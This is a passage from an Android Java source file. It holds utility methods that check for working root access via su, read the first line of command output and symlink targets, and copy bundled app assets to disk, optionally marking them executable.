            reader.join(1000);
            return reader.isAlive() ? null : out.toString();
        } catch (Throwable t) {
            return null;
        } finally {
            if (process != null) {
                process.destroy();
            }
        }
    }

    private static boolean suUsable() {
        String out = runAndRead(OVERLAY_SU_TIMEOUT_MS, "su", "--mount-master", "-c", "id");
        if (out != null && out.contains("uid=0")) {
            return true;
        }
        out = runAndRead(OVERLAY_SU_TIMEOUT_MS, "su", "-c", "id");
        return out != null && out.contains("uid=0");
    }

    private static String firstLine(String value) {
        if (value == null) {
            return "unavailable";
        }
        int nl = value.indexOf('\n');
        return nl < 0 ? value.trim() : value.substring(0, nl).trim();
    }

    private static String readLink(String path) {
        try {
            Path p = Paths.get(path);
            return Files.readSymbolicLink(p).toString();
        } catch (Throwable t) {
            return "?";
        }
    }

    static void stageAsset(Context ctx, String name, boolean executable, File dir) throws IOException {
        File dest = new File(dir, name);
        File tmp = new File(dest.getPath() + ".tmp." + android.os.Process.myPid()
                + "." + System.nanoTime());

        try (InputStream in = ctx.getAssets().open(name);
             OutputStream out = new FileOutputStream(tmp)) {
            byte[] buf = new byte[65536];
            int n;
            while ((n = in.read(buf)) > 0) {
                out.write(buf, 0, n);
            }
        } catch (IOException e) {
            //noinspection ResultOfMethodCallIgnored
            tmp.delete();
            throw e;
        }

        if (!tmp.renameTo(dest)) {
            // rename(2) does not replace an existing target on every
            // filesystem Android uses. Drop the stale file and retry once;
            // the caller re-stages on demand anyway.
            //noinspection ResultOfMethodCallIgnored
            dest.delete();
            if (!tmp.renameTo(dest)) {
                //noinspection ResultOfMethodCallIgnored
                tmp.delete();
                throw new IOException("rename failed: " + dest);
            }
        }
        if (executable) {
            //noinspection ResultOfMethodCallIgnored
            dest.setExecutable(true, false);
        }
    }

    private static void closeQuietly(AutoCloseable closeable) {
        if (closeable != null) {
            try {
                closeable.close();
            } catch (Throwable ignored) {
            }
        }
    }
}
